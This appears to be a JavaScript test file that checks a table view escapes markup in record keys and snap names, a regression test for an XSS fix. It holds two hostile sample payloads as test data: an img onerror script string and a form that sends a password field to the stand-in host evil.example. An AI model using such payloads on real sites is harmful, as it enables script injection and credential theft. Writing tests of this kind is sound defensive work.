// @vitest-environment jsdom
/***********************************************************************
 *          tranger_view_record_is_text.test.js
 *
 *      What a topic holds is TEXT in the cards of C_TRANGER_VIEW. The
 *      columns of a card are the KEYS of its records, written by whoever
 *      writes the topic, and the `uflag` cell prints the name of a snap,
 *      which an operator typed. Tabulator puts a string title, and what a
 *      formatter returns as a string, into the page with innerHTML.
 *
 *      Until gui_treedb 1.5.5 a record with a key "<img src=x onerror=…>"
 *      put an <img> in the header of its card, and a snap named so put it
 *      in every `uflag` cell.
 *
 *      A real Tabulator under jsdom, with the columns the view builds:
 *      tune_columns() over autoColumns (a Rows card) and
 *      columns_from_row() (a Live card, seeded by its first record).
 *
 *          Copyright (c) 2026, ArtGins.
 *          All Rights Reserved.
 ***********************************************************************/
import {describe, test, expect, beforeAll} from "vitest";
import i18next from "i18next";
import {TabulatorFull as Tabulator} from "tabulator-tables";

if(typeof globalThis.ResizeObserver === "undefined") {
    globalThis.ResizeObserver = class {
        observe() {}
        unobserve() {}
        disconnect() {}
    };
}

const {tune_columns, columns_from_row} = await import("./c_tranger_view.js");

const IMG = `<img src=x onerror="window.__sec63=1">`;
const FORM = `<form action="https://evil.example"><input name=password></form>`;

beforeAll(async () => {
    await i18next.init({lng: "en", resources: {}});
});

function built(table)
{
    return new Promise((resolve) => {
        table.on("tableBuilt", () => {
            resolve();
        });
    });
}

function host()
{
    let $div = document.createElement("div");
    document.body.appendChild($div);
    return $div;
}

function injected($el)
{
    return [...$el.querySelectorAll("img, form, a[href^='javascript'], script, iframe, svg")];
}

function titles_of(table)
{
    return [...table.element.querySelectorAll(".tabulator-col-title")].map(
        ($t) => $t.textContent.trim());
}

/*  A cell, painted the way Tabulator paints what a formatter returns
 *  (jsdom lays nothing out, so Tabulator draws no row).  */
function paint(table, field, value)
{
    let $cell = document.createElement("div");
    let out = table.getColumn(field).getDefinition().formatter({getValue: () => value});
    if(out instanceof Node) {
        $cell.appendChild(out);
    } else {
        $cell.innerHTML = out;
    }
    return $cell;
}

function card(snaps)
{
    return {key: "k1", get_snaps: () => snaps};
}

describe("the columns of a card are the keys of its records: text", () => {

    test("a Rows card: autoColumns over a page whose record has a key with markup", async () => {
        let c = card(null);
        let table = new Tabulator(host(), {
            pagination: true,
            paginationMode: "remote",
            paginationSize: 1,
            ajaxURL: "get-page",
            ajaxRequestFunc: () => {
                return Promise.resolve({last_page: 1, data: [{rowid: 1, [IMG]: "v", [FORM]: "w"}]});
            },
            autoColumns: true,
            autoColumnsDefinitions: (defs) => tune_columns(defs, c, false)
        });
        await built(table);
        await table.setPage(1);

        expect(injected(table.element)).toEqual([]);
        expect(titles_of(table)).toEqual(["rowid", IMG, FORM]);
        expect(window.__sec63).toBeUndefined();
        table.destroy();
    });

    test("a Live card: seeded by a first record whose key has markup", async () => {
        let table = new Tabulator(host(), {columns: [], data: []});
        await built(table);
        table.setColumns(columns_from_row({rowid: 1, [IMG]: "v", __rec: {}}, card(null)));

        expect(injected(table.element)).toEqual([]);
        expect(titles_of(table)).toEqual(["rowid", IMG]);
        /*  Its filter box is still there to be named  */
        expect(table.element.querySelectorAll(".tabulator-header-filter input").length).toBe(2);
        table.destroy();
    });
});

describe("the flags of a record print as text", () => {

    test("uflag: the name of a snap with markup", async () => {
        let table = new Tabulator(host(), {columns: [], data: []});
        await built(table);
        table.setColumns(columns_from_row({rowid: 1, uflag: 1, sflag: 1}, card({"1": IMG})));

        let $cell = paint(table, "uflag", 1);
        expect(injected($cell)).toEqual([]);
        expect($cell.textContent).toBe(`0x1 snap ${IMG}`);
        /*  A plain name prints as it always did  */
        table.setColumns(columns_from_row({rowid: 1, uflag: 1}, card({"1": "18-sep"})));
        expect(paint(table, "uflag", 1).textContent).toBe("0x1 snap 18-sep");
        expect(paint(table, "uflag", 0).textContent).toBe("0x0");
        table.destroy();
    });

    test("the header filter of uflag still finds the printed name", async () => {
        let defs = columns_from_row({uflag: 1}, card({"1": "18-sep"}));
        let uflag = defs.find((d) => d.field === "uflag");
        expect(uflag.headerFilterFunc("18-sep", 1)).toBe(true);
        expect(uflag.headerFilterFunc(">0", 1)).toBe(true);
        expect(uflag.headerFilterFunc("19-sep", 1)).toBe(false);
    });

    test("sflag prints the names of its bits, as text", async () => {
        let table = new Tabulator(host(), {columns: [], data: []});
        await built(table);
        table.setColumns(columns_from_row({sflag: 1}, card(null)));
        let $cell = paint(table, "sflag", 0x1);
        expect($cell.textContent).toMatch(/^0x1/);
        expect($cell.children.length).toBe(0);
        table.destroy();
    });
});
